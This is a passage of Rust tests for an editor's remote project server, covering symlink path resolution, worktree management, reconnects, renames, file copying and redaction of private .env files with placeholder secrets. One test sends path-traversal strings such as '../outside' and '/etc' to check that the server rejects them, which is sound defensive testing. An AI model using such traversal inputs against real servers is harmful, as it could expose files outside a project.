            .update(cx, |project, cx| project.resolve_abs_file_path(path, cx))
            .await
            .expect("existing file path should resolve without canonicalization");
        assert_eq!(resolved_file_path.abs_path(), Some(path));
    }
}

#[gpui::test]
async fn test_resolve_abs_file_path_canonical(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {},
            "project2": {"README.md": "# project 2"},
        }),
    )
    .await;
    fs.insert_symlink(
        path!("/code/project1/linked"),
        PathBuf::from(path!("/code/project2")),
    )
    .await;

    let (remote_project, _headless) = init_test(&fs, cx, server_cx).await;
    let local_project = Project::test(fs, [], cx).await;
    for project in [remote_project, local_project] {
        let path = path!("/code/project1/linked/README.md");
        let resolved_path = project
            .update(cx, |project, cx| project.resolve_abs_path(path, cx))
            .await
            .expect("existing path should resolve without canonicalization");
        assert_eq!(resolved_path.abs_path(), Some(path));

        for path in [
            path!("/code/project1/linked"),
            path!("/code/project1/linked/missing.md"),
        ] {
            let resolved_path = project
                .update(cx, |project, cx| {
                    project.resolve_abs_file_path_canonical(path, cx)
                })
                .await
                .expect("missing files and directories should not cause resolution errors");
            assert!(resolved_path.is_none(), "{path}");
        }

        let (worktree, _) = project
            .update(cx, |project, cx| {
                project.find_or_create_worktree(path!("/code/project2/README.md"), false, cx)
            })
            .await
            .expect("canonical file worktree should open");
        worktree.read_with(cx, |worktree, _| {
            assert!(!worktree.is_visible());
            assert!(worktree.is_single_file());
        });

        for path in [
            path!("/code/project1/../project2/README.md"),
            path!("/code/project1/linked/README.md"),
        ] {
            let resolved_path = project
                .update(cx, |project, cx| {
                    project.resolve_abs_file_path_canonical(path, cx)
                })
                .await
                .expect("existing file path should canonicalize without errors")
                .expect("existing path should resolve");
            assert!(resolved_path.is_file());
            assert_eq!(
                resolved_path.abs_path(),
                Some(path!("/code/project2/README.md")),
                "{path}"
            );
            let (opened_worktree, relative_path) = project
                .update(cx, |project, cx| {
                    project.find_or_create_worktree(
                        resolved_path.abs_path().expect("path should be absolute"),
                        false,
                        cx,
                    )
                })
                .await
                .expect("resolved file worktree should open");
            assert!(relative_path.is_empty());
            opened_worktree.read_with(cx, |opened_worktree, cx| {
                assert_eq!(opened_worktree.id(), worktree.read(cx).id(), "{path}");
                assert_eq!(project.read(cx).worktrees(cx).count(), 1);
            });
        }

        let (project_worktree, _) = project
            .update(cx, |project, cx| {
                project.find_or_create_worktree(path!("/code/project1"), true, cx)
            })
            .await
            .unwrap();
        let alias = project_worktree.read_with(cx, |worktree, _| {
            ProjectPath::from((worktree.id(), rel_path("linked/README.md")))
        });
        let buffer = project
            .update(cx, |project, cx| project.open_buffer(alias.clone(), cx))
            .await
            .unwrap();
        buffer.update(cx, |buffer, cx| {
            buffer.edit([(0..0, "unsaved ")], None, cx);
        });

        let resolved = project
            .update(cx, |project, cx| {
                project.resolve_abs_file_link(path!("/code/project1//linked/README.md"), cx)
            })
            .await
            .unwrap()
            .unwrap();
        assert_eq!(resolved.project_path(), Some(&alias));
        let reopened = project
            .update(cx, |project, cx| {
                project.open_buffer(resolved.project_path().unwrap().clone(), cx)
            })
            .await
            .unwrap();
        assert_eq!(reopened, buffer);
        buffer.read_with(cx, |buffer, _| {
            assert_eq!(buffer.text(), "unsaved # project 2");
            assert!(buffer.is_dirty());
        });
        project.read_with(cx, |project, cx| {
            assert_eq!(project.worktrees(cx).count(), 2);
        });
    }
}

#[gpui::test(iterations = 10)]
async fn test_canceling_buffer_opening(cx: &mut TestAppContext, server_cx: &mut TestAppContext) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        "/code",
        json!({
            "project1": {
                ".git": {},
                "README.md": "# project 1",
                "src": {
                    "lib.rs": "fn one() -> usize { 1 }"
                }
            },
        }),
    )
    .await;

    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    let (worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree("/code/project1", true, cx)
        })
        .await
        .unwrap();
    let worktree_id = worktree.read_with(cx, |tree, _| tree.id());

    // Open a buffer on the client but cancel after a random amount of time.
    let buffer = project.update(cx, |p, cx| {
        p.open_buffer((worktree_id, rel_path("src/lib.rs")), cx)
    });
    cx.executor().simulate_random_delay().await;
    drop(buffer);

    // Try opening the same buffer again as the client, and ensure we can
    // still do it despite the cancellation above.
    let buffer = project
        .update(cx, |p, cx| {
            p.open_buffer((worktree_id, rel_path("src/lib.rs")), cx)
        })
        .await
        .unwrap();

    buffer.read_with(cx, |buf, _| {
        assert_eq!(buf.text(), "fn one() -> usize { 1 }")
    });
}

#[gpui::test]
async fn test_removing_remote_worktree_keeps_remaining_repository_active(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "remaining": { ".git": {}, "file.txt": "remaining" },
            "active": { ".git": {}, "file.txt": "active" },
            "other": { ".git": {}, "file.txt": "other" },
        }),
    )
    .await;

    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    let mut worktree_ids = HashMap::default();
    for name in ["remaining", "active", "other"] {
        let root = Path::new(path!("/code")).join(name);
        let (worktree, _) = project
            .update(cx, |project, cx| {
                project.find_or_create_worktree(root, true, cx)
            })
            .await
            .expect("open remote worktree");
        worktree_ids.insert(name, worktree.read_with(cx, |worktree, _| worktree.id()));
    }
    cx.run_until_parked();

    let git_store = project.read_with(cx, |project, _| project.git_store().clone());
    let repository_for_name = |name: &str, cx: &mut TestAppContext| {
        let root = Path::new(path!("/code")).join(name);
        git_store.read_with(cx, |git_store, cx| {
            git_store
                .repositories()
                .values()
                .find(|repository| repository.read(cx).work_directory_abs_path.as_ref() == root)
                .cloned()
                .expect("remote repository is available")
        })
    };
    let active_repository = repository_for_name("active", cx);
    let remaining_repository = repository_for_name("remaining", cx);
    active_repository.update(cx, |repository, cx| repository.set_as_active_repository(cx));

    for (name, expected_repository, expected_count) in [
        ("other", Some(active_repository), 2),
        ("active", Some(remaining_repository), 1),
        ("remaining", None, 0),
    ] {
        let worktree_id = *worktree_ids.get(name).expect("remote worktree exists");
        project.update(cx, |project, cx| project.remove_worktree(worktree_id, cx));
        cx.run_until_parked();

        git_store.read_with(cx, |git_store, _| {
            assert_eq!(git_store.repositories().len(), expected_count);
            assert_eq!(
                git_store.active_repository(),
                expected_repository,
                "removing {name} should preserve a remaining active repository"
            );
        });
    }
}

#[gpui::test]
async fn test_adding_then_removing_then_adding_worktrees(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".git": {},
                "README.md": "# project 1",
                "src": {
                    "lib.rs": "fn one() -> usize { 1 }"
                }
            },
            "project2": {
                "README.md": "# project 2",
            },
        }),
    )
    .await;

    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    let (_worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap();

    let (worktree_2, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project2"), true, cx)
        })
        .await
        .unwrap();
    let worktree_id_2 = worktree_2.read_with(cx, |tree, _| tree.id());

    project.update(cx, |project, cx| project.remove_worktree(worktree_id_2, cx));

    let (worktree_2, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project2"), true, cx)
        })
        .await
        .unwrap();

    cx.run_until_parked();
    worktree_2.update(cx, |worktree, _cx| {
        assert!(worktree.is_visible());
        let entries = worktree.entries(true, 0).collect::<Vec<_>>();
        assert_eq!(entries.len(), 2);
        assert_eq!(entries[1].path.as_unix_str(), "README.md")
    })
}

#[gpui::test]
async fn test_removing_missing_worktree_does_not_send_project_update(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                "README.md": "# project 1",
            },
            "outside.txt": "not part of the project",
        }),
    )
    .await;

    let (project, headless) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap();
    let (outside_worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/outside.txt"), false, cx)
        })
        .await
        .unwrap();
    let outside_worktree_id = outside_worktree.read_with(cx, |worktree, _| worktree.id());
    cx.run_until_parked();

    let server_worktree_store =
        headless.read_with(server_cx, |headless, _| headless.worktree_store.clone());
    server_worktree_store.read_with(server_cx, |worktree_store, cx| {
        assert!(
            worktree_store
                .worktree_for_id(outside_worktree_id, cx)
                .is_some()
        );
    });

    // Releasing the client's handle removes the worktree on the server.
    cx.update(|_| drop(outside_worktree));
    cx.run_until_parked();
    server_worktree_store.read_with(server_cx, |worktree_store, cx| {
        assert!(
            worktree_store
                .worktree_for_id(outside_worktree_id, cx)
                .is_none()
        );
    });

    let project_updates_sent = Arc::new(AtomicUsize::new(0));
    let _subscription = server_cx.update(|cx| {
        let project_updates_sent = project_updates_sent.clone();
        cx.subscribe(&server_worktree_store, move |_, event, _| {
            if matches!(event, WorktreeStoreEvent::WorktreeUpdateSent(_)) {
                project_updates_sent.fetch_add(1, Ordering::SeqCst);
            }
        })
    });

    // The client asks for the same removal again whenever it releases a handle
    // that it re-created from a project update sent before the removal.
    let proto_client = project.read_with(cx, |project, cx| {
        project.remote_client().unwrap().read(cx).proto_client()
    });
    proto_client
        .request(proto::RemoveWorktree {
            worktree_id: outside_worktree_id.to_proto(),
        })
        .await
        .unwrap();
    cx.run_until_parked();

    assert_eq!(
        project_updates_sent.load(Ordering::SeqCst),
        0,
        "removing a worktree that is already gone must not announce the unchanged worktrees again"
    );
}

#[gpui::test]
async fn test_open_server_settings(cx: &mut TestAppContext, server_cx: &mut TestAppContext) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".git": {},
                "README.md": "# project 1",
                "src": {
                    "lib.rs": "fn one() -> usize { 1 }"
                }
            },
        }),
    )
    .await;

    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    let buffer = project.update(cx, |project, cx| project.open_server_settings(cx));
    cx.executor().run_until_parked();

    let buffer = buffer.await.unwrap();

    cx.update(|cx| {
        assert_eq!(
            buffer.read(cx).text(),
            initial_server_settings_content()
                .to_string()
                .replace("\r\n", "\n")
        )
    })
}

#[gpui::test(iterations = 20)]
async fn test_reconnect(cx: &mut TestAppContext, server_cx: &mut TestAppContext) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".git": {},
                "README.md": "# project 1",
                "src": {
                    "lib.rs": "fn one() -> usize { 1 }"
                }
            },
        }),
    )
    .await;

    let (project, _headless) = init_test(&fs, cx, server_cx).await;

    let (worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap();

    let worktree_id = worktree.read_with(cx, |worktree, _| worktree.id());
    let buffer = project
        .update(cx, |project, cx| {
            project.open_buffer((worktree_id, rel_path("src/lib.rs")), cx)
        })
        .await
        .unwrap();

    buffer.update(cx, |buffer, cx| {
        assert_eq!(buffer.text(), "fn one() -> usize { 1 }");
        let ix = buffer.text().find('1').unwrap();
        buffer.edit([(ix..ix + 1, "100")], None, cx);
    });

    let client = cx.read(|cx| project.read(cx).remote_client().unwrap());
    let reconnected = Arc::new(AtomicBool::new(false));
    let _subscription = cx.update(|cx| {
        let reconnected = reconnected.clone();
        cx.subscribe(&client, move |_client, event, _cx| {
            if matches!(event, RemoteClientEvent::Reconnected) {
                reconnected.store(true, Ordering::SeqCst);
            }
        })
    });
    client
        .update(cx, |client, cx| client.simulate_disconnect(cx))
        .detach();

    project
        .update(cx, |project, cx| project.save_buffer(buffer.clone(), cx))
        .await
        .unwrap();

    assert_eq!(
        fs.load(path!("/code/project1/src/lib.rs").as_ref())
            .await
            .unwrap(),
        "fn one() -> usize { 100 }"
    );

    cx.run_until_parked();
    assert!(
        reconnected.load(Ordering::SeqCst),
        "a successful reconnect should emit RemoteClientEvent::Reconnected"
    );
}

#[gpui::test]
async fn test_remote_root_rename(cx: &mut TestAppContext, server_cx: &mut TestAppContext) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        "/code",
        json!({
            "project1": {
                ".git": {},
                "README.md": "# project 1",
            },
        }),
    )
    .await;

    let (project, _) = init_test(&fs, cx, server_cx).await;

    let (worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree("/code/project1", true, cx)
        })
        .await
        .unwrap();

    cx.run_until_parked();

    fs.rename(
        &PathBuf::from("/code/project1"),
        &PathBuf::from("/code/project2"),
        Default::default(),
    )
    .await
    .unwrap();

    cx.run_until_parked();
    worktree.update(cx, |worktree, _| {
        assert_eq!(worktree.root_name(), "project2")
    })
}

#[gpui::test]
async fn test_remote_private_file_redaction(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/project"),
        json!({
            ".env": "TOKEN=secret\n",
            "nested": { ".env.local": "TOKEN=secret\n" },
            "custom.env": "TOKEN=secret\n",
            "public.env": "TOKEN=secret\n",
        }),
    )
    .await;

    let (project, headless) = init_test(&fs, cx, server_cx).await;
    server_cx.update(|cx| {
        SettingsStore::update_global(cx, |store, cx| {
            store
                .set_server_settings(r#"{"private_files": ["...", "**/custom.env"]}"#, cx)
                .expect("valid server settings");
        });
    });
    let env_language = headless
        .read_with(server_cx, |headless, _| {
            headless.languages.language_for_name("Env")
        })
        .await
        .expect("env language");
    cx.update(|cx| {
        theme_settings::init(theme::LoadThemes::JustBase, cx);
        editor::init(cx);
    });

    let (worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/project"), true, cx)
        })
        .await
        .expect("open remote worktree");
    let worktree_id = worktree.read_with(cx, |worktree, _| worktree.id());
    let cx = cx.add_empty_window();

    for (path, is_private) in [
        (".env", true),
        ("nested/.env.local", true),
        ("custom.env", true),
        ("public.env", false),
    ] {
        let buffer = project
            .update(cx, |project, cx| {
                project.open_buffer((worktree_id, rel_path(path)), cx)
            })
            .await
            .expect("open remote buffer");
        buffer.update(cx, |buffer, cx| {
            assert_eq!(buffer.file().expect("remote file").is_private(), is_private);
            buffer.set_language(Some(env_language.clone()), cx);
        });
        buffer
            .read_with(cx, |buffer, _| buffer.parsing_idle())
            .await;
        let editor = cx.new_window_entity(|window, cx| {
            Editor::for_buffer(buffer, Some(project.clone()), window, cx)
        });

        for enabled in [true, false] {
            cx.update(|_, cx| {
                SettingsStore::update_global(cx, |store, cx| {
                    store.update_user_settings(cx, |settings| {
                        settings.editor.redact_private_values = Some(enabled);
                    });
                });
            });
            editor.update(cx, |editor, cx| {
                let snapshot = editor.display_snapshot(cx);
                let ranges =
                    editor.redacted_ranges(editor::Anchor::Min..editor::Anchor::Max, &snapshot, cx);
                let points = ranges
                    .iter()
                    .map(|range| range.start.to_point(&snapshot)..range.end.to_point(&snapshot))
                    .collect::<Vec<_>>();
                let expected = if is_private && enabled {
                    vec![Point::new(0, 6)..Point::new(0, 12)]
                } else {
                    vec![]
                };
                assert_eq!(points, expected, "{path}, redaction enabled: {enabled}");
            });
        }
    }
}

#[gpui::test]
async fn test_remote_private_file_rename(cx: &mut TestAppContext, server_cx: &mut TestAppContext) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(path!("/project"), json!({".env": "TOKEN=secret\n"}))
        .await;
    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/project"), true, cx)
        })
        .await
        .expect("open remote worktree");
    let buffer = project
        .update(cx, |project, cx| {
            project.open_local_buffer(path!("/project/.env"), cx)
        })
        .await
        .expect("open remote env file");
    buffer.read_with(cx, |buffer, _| {
        assert!(buffer.file().expect("remote file").is_private());
    });

    for (from, to, is_private) in [
        (path!("/project/.env"), path!("/project/public.env"), false),
        (path!("/project/public.env"), path!("/project/.env"), true),
    ] {
        fs.rename(Path::new(from), Path::new(to), Default::default())
            .await
            .expect("rename remote file");
        cx.run_until_parked();
        buffer.read_with(cx, |buffer, _| {
            assert_eq!(buffer.file().expect("remote file").is_private(), is_private);
        });
    }
}

#[gpui::test]
async fn test_remote_rename_entry(cx: &mut TestAppContext, server_cx: &mut TestAppContext) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        "/code",
        json!({
            "project1": {
                ".git": {},
                "README.md": "# project 1",
            },
        }),
    )
    .await;

    let (project, _) = init_test(&fs, cx, server_cx).await;
    let (worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree("/code/project1", true, cx)
        })
        .await
        .unwrap();

    cx.run_until_parked();

    let entry = project
        .update(cx, |project, cx| {
            let worktree = worktree.read(cx);
            let entry = worktree.entry_for_path(rel_path("README.md")).unwrap();
            project.rename_entry(entry.id, (worktree.id(), rel_path("README.rst")).into(), cx)
        })
        .await
        .unwrap()
        .into_included()
        .unwrap();

    cx.run_until_parked();

    worktree.update(cx, |worktree, _| {
        assert_eq!(
            worktree.entry_for_path(rel_path("README.rst")).unwrap().id,
            entry.id
        )
    });
}

#[gpui::test]
async fn test_remote_rescan_worktrees(cx: &mut TestAppContext, server_cx: &mut TestAppContext) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                "README.md": "# project 1",
                "removed.txt": "",
            },
        }),
    )
    .await;

    let (project, _headless_project) = init_test(&fs, cx, server_cx).await;
    let (worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap();
    cx.run_until_parked();

    fs.pause_events();
    fs.insert_file(path!("/code/project1/created.txt"), Vec::new())
        .await;
    fs.remove_file(
        Path::new(path!("/code/project1/removed.txt")),
        Default::default(),
    )
    .await
    .unwrap();
    // The server's watcher never reports these changes.
    fs.clear_buffered_events();
    fs.unpause_events_and_flush();
    cx.run_until_parked();

    worktree.read_with(cx, |worktree, _| {
        assert!(worktree.entry_for_path(rel_path("created.txt")).is_none());
        assert!(worktree.entry_for_path(rel_path("removed.txt")).is_some());
    });

    project
        .update(cx, |project, cx| project.rescan_worktrees(cx))
        .await
        .unwrap();

    worktree.read_with(cx, |worktree, _| {
        assert!(worktree.entry_for_path(rel_path("created.txt")).is_some());
        assert!(worktree.entry_for_path(rel_path("removed.txt")).is_none());
    });
}

#[gpui::test]
async fn test_remote_watch_priority_reaches_the_server(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                "src": { "lib.rs": "" },
                "docs": { "guide": {} },
            },
        }),
    )
    .await;

    let (project, headless) = init_test(&fs, cx, server_cx).await;
    let (worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap();
    let worktree_id = worktree.read_with(cx, |worktree, _| worktree.id());
    cx.run_until_parked();

    let server_worktree = headless.read_with(server_cx, |headless, cx| {
        headless
            .worktree_store
            .read(cx)
            .worktree_for_id(worktree_id, cx)
            .expect("the server's worktree")
    });
    let server_priority = |server_cx: &mut TestAppContext| {
        server_worktree.read_with(server_cx, |worktree, _| {
            worktree
                .as_local()
                .expect("a local worktree on the server")
                .watch_priority_paths()
                .iter()
                .map(|path| path.as_unix_str().to_owned())
                .collect::<Vec<_>>()
        })
    };
    let settle = |cx: &mut TestAppContext, server_cx: &mut TestAppContext| {
        cx.executor()
            .advance_clock(project::watch_priority::WATCH_PRIORITY_DEBOUNCE);
        cx.run_until_parked();
        server_cx.run_until_parked();
    };
    let set_panel = |paths: &[&str], cx: &mut TestAppContext| {
        project.update(cx, |project, cx| {
            project.set_panel_watch_priority(
                worktree_id,
                paths.iter().map(|path| rel_path(path).into_arc()).collect(),
                cx,
            )
        });
    };

    set_panel(&["", "docs"], cx);
    let buffer = project
        .update(cx, |project, cx| {
            project.open_buffer((worktree_id, rel_path("src/lib.rs")), cx)
        })
        .await
        .unwrap();
    settle(cx, server_cx);
    assert_eq!(server_priority(server_cx), ["src", "", "docs"]);

    // An unchanged set is not sent again.
    server_worktree.update(server_cx, |worktree, cx| {
        worktree.set_watch_priority(vec![rel_path("sentinel").into_arc()], cx)
    });
    set_panel(&["docs", ""], cx);
    settle(cx, server_cx);
    assert_eq!(server_priority(server_cx), ["sentinel"]);

    set_panel(&["", "docs", "docs/guide"], cx);
    settle(cx, server_cx);
    assert_eq!(
        server_priority(server_cx),
        ["src", "", "docs", "docs/guide"]
    );

    cx.update(|_| drop(buffer));
    cx.run_until_parked();
    settle(cx, server_cx);
    assert_eq!(server_priority(server_cx), ["", "docs", "docs/guide"]);

    // The server holds no path that leaves the worktree, and only so many.
    let (client, project_id) = worktree.read_with(cx, |worktree, _| {
        let worktree = worktree.as_remote().expect("a remote worktree");
        (worktree.client(), worktree.project_id())
    });
    let mut paths = [
        "..",
        "../outside",
        "docs/../..",
        "/etc",
        "docs/./guide",
        "docs",
    ]
    .map(String::from)
    .to_vec();
    paths.extend((0..5000).map(|index| format!("dir{index:05}")));
    client
        .request(proto::SetWorktreeWatchPriority {
            project_id,
            worktree_id: worktree_id.to_proto(),
            paths,
        })
        .await
        .expect("acknowledged");
    server_cx.run_until_parked();
    let held = server_priority(server_cx);
    assert_eq!(held.len(), 4091, "4096 taken, 5 of them invalid");
    assert_eq!(held[0], "docs");
    assert_eq!(held[1], "dir00000");
    assert_eq!(held[4090], "dir04089");
}

#[gpui::test]
async fn test_remote_entries_carry_the_hosts_private_files_verdict(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".env": "SECRET=1",
                "main.rs": "fn main() {}",
            },
        }),
    )
    .await;

    let (project, _headless_project) = init_test(&fs, cx, server_cx).await;
    let (worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap();
    cx.run_until_parked();

    let worktree_id = worktree.read_with(cx, |worktree, _| {
        assert!(worktree.is_remote());
        let env_entry = worktree.entry_for_path(rel_path(".env")).unwrap();
        assert!(env_entry.is_private);
        let main_entry = worktree.entry_for_path(rel_path("main.rs")).unwrap();
        assert!(!main_entry.is_private);
        worktree.id()
    });

    let env_buffer = project
        .update(cx, |project, cx| {
            project.open_buffer((worktree_id, rel_path(".env")), cx)
        })
        .await
        .unwrap();
    let main_buffer = project
        .update(cx, |project, cx| {
            project.open_buffer((worktree_id, rel_path("main.rs")), cx)
        })
        .await
        .unwrap();
    env_buffer.read_with(cx, |buffer, _| {
        assert!(buffer.file().unwrap().is_private());
    });
    main_buffer.read_with(cx, |buffer, _| {
        assert!(!buffer.file().unwrap().is_private());
    });
}

#[gpui::test]
async fn test_remote_rename_entry_onto_existing_path(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        "/code",
        json!({
            "project1": {
                ".git": {},
                "README.md": "# project 1",
                "README.rst": "existing",
            },
        }),
    )
    .await;

    let (project, _) = init_test(&fs, cx, server_cx).await;
    let (worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree("/code/project1", true, cx)
        })
        .await
        .unwrap();

    cx.run_until_parked();

    let err = project
        .update(cx, |project, cx| {
            let worktree = worktree.read(cx);
            let entry = worktree.entry_for_path(rel_path("README.md")).unwrap();
            project.rename_entry(entry.id, (worktree.id(), rel_path("README.rst")).into(), cx)
        })
        .await
        .unwrap_err();

    assert_eq!(
        err.error_code(),
        ErrorCode::AlreadyExists,
        "the collision should survive the trip from the server: {err:#}"
    );

    // Nothing was overwritten on the server.
    assert_eq!(
        fs.load("/code/project1/README.md".as_ref()).await.unwrap(),
        "# project 1"
    );
    assert_eq!(
        fs.load("/code/project1/README.rst".as_ref()).await.unwrap(),
        "existing"
    );
}

#[gpui::test]
async fn test_copy_file_into_remote_project(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let remote_fs = FakeFs::new(server_cx.executor());
    remote_fs
        .insert_tree(
            path!("/code"),
            json!({
                "project1": {
                    ".git": {},
                    "README.md": "# project 1",
                    "src": {
                        "main.rs": ""
                    }
                },
            }),
        )
        .await;

    let (project, _) = init_test(&remote_fs, cx, server_cx).await;
    let (worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap();

    cx.run_until_parked();

    let local_fs = project
        .read_with(cx, |project, _| project.fs().clone())
        .as_fake();
    local_fs
        .insert_tree(
            path!("/local-code"),
            json!({
                "dir1": {
                    "file1": "file 1 content",
                    "dir2": {
                        "file2": "file 2 content",
                        "dir3": {
                            "file3": ""
                        },
                        "dir4": {}
                    },
                    "dir5": {}
                },
                "file4": "file 4 content"
            }),
        )
        .await;

    worktree
        .update(cx, |worktree, cx| {
            worktree.copy_external_entries(
                rel_path("src").into(),
                vec![
                    Path::new(path!("/local-code/dir1/file1")).into(),
                    Path::new(path!("/local-code/dir1/dir2")).into(),
                ],
                local_fs.clone(),
                cx,
            )
        })
        .await
        .unwrap();

    assert_eq!(
        remote_fs.paths(true),
        vec![
            PathBuf::from(path!("/")),
            PathBuf::from(path!("/code")),
            PathBuf::from(path!("/code/project1")),
            PathBuf::from(path!("/code/project1/.git")),
            PathBuf::from(path!("/code/project1/README.md")),
            PathBuf::from(path!("/code/project1/src")),
            PathBuf::from(path!("/code/project1/src/dir2")),
            PathBuf::from(path!("/code/project1/src/file1")),
            PathBuf::from(path!("/code/project1/src/main.rs")),
            PathBuf::from(path!("/code/project1/src/dir2/dir3")),
            PathBuf::from(path!("/code/project1/src/dir2/dir4")),
            PathBuf::from(path!("/code/project1/src/dir2/file2")),
            PathBuf::from(path!("/code/project1/src/dir2/dir3/file3")),
        ]
    );
    assert_eq!(
        remote_fs
            .load(path!("/code/project1/src/file1").as_ref())
            .await
            .unwrap(),
        "file 1 content"
    );
    assert_eq!(
        remote_fs
            .load(path!("/code/project1/src/dir2/file2").as_ref())
            .await
            .unwrap(),
        "file 2 content"
    );
    assert_eq!(
        remote_fs
            .load(path!("/code/project1/src/dir2/dir3/file3").as_ref())
            .await
            .unwrap(),
        ""
    );
}

#[gpui::test]
async fn test_remote_root_repo_common_dir(cx: &mut TestAppContext, server_cx: &mut TestAppContext) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        "/code",
        json!({
            "main_repo": {
                ".git": {},
                "file.txt": "content",
            },
            "no_git": {
                "file.txt": "content",
            },
        }),
    )
    .await;

    // Create a linked worktree that points back to main_repo's .git.
    fs.add_linked_worktree_for_repo(
        Path::new("/code/main_repo/.git"),
        false,
        GitWorktree {
            path: PathBuf::from("/code/linked_worktree"),
            ref_name: Some("refs/heads/feature-branch".into()),
            sha: "abc123".into(),
            is_main: false,
            is_bare: false,
        },
    )
    .await;

    let (project, _headless) = init_test(&fs, cx, server_cx).await;

    // Main repo: root_repo_common_dir should be the .git directory itself.
    let (worktree_main, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree("/code/main_repo", true, cx)
        })
        .await
        .unwrap();
    cx.executor().run_until_parked();

    let (common_dir, is_linked_worktree) = worktree_main.read_with(cx, |worktree, _| {
        (
            worktree.snapshot().root_repo_common_dir().cloned(),
            worktree.snapshot().root_repo_is_linked_worktree(),
        )
    });
    assert_eq!(
        common_dir.as_deref(),
        Some(Path::new("/code/main_repo/.git")),
    );
    assert!(!is_linked_worktree);

    // Linked worktree: root_repo_common_dir should point to the main repo's .git.
    let (worktree_linked, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree("/code/linked_worktree", true, cx)
        })
        .await
        .unwrap();
    cx.executor().run_until_parked();

    let (common_dir, is_linked_worktree) = worktree_linked.read_with(cx, |worktree, _| {
        (
            worktree.snapshot().root_repo_common_dir().cloned(),
            worktree.snapshot().root_repo_is_linked_worktree(),
        )
    });
    assert_eq!(
        common_dir.as_deref(),
        Some(Path::new("/code/main_repo/.git")),
    );
    assert!(is_linked_worktree);

    let main_worktree_paths = project.read_with(cx, |project, cx| {
        project
            .worktree_paths(cx)
            .main_worktree_path_list()
            .ordered_paths()
            .map(|path| path.to_path_buf())
            .collect::<Vec<_>>()
    });
    assert_eq!(
        main_worktree_paths,
        vec![
            PathBuf::from("/code/main_repo"),
            PathBuf::from("/code/main_repo"),
        ]
    );

    // No git repo: root_repo_common_dir should be None.
    let (worktree_no_git, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree("/code/no_git", true, cx)
        })
        .await
        .unwrap();
    cx.executor().run_until_parked();

    let (common_dir, is_linked_worktree) = worktree_no_git.read_with(cx, |worktree, _| {
        (
            worktree.snapshot().root_repo_common_dir().cloned(),
            worktree.snapshot().root_repo_is_linked_worktree(),
        )
    });
    assert_eq!(common_dir, None);
    assert!(!is_linked_worktree);
}

#[gpui::test]
async fn test_remote_search_commits_streams_proto_chunks(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    const COMMIT_COUNT: usize = 900;
    const RESPONSE_MAX_SIZE: usize = 100;

    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".git": {},
                "file.txt": "content",
            },
        }),
    )
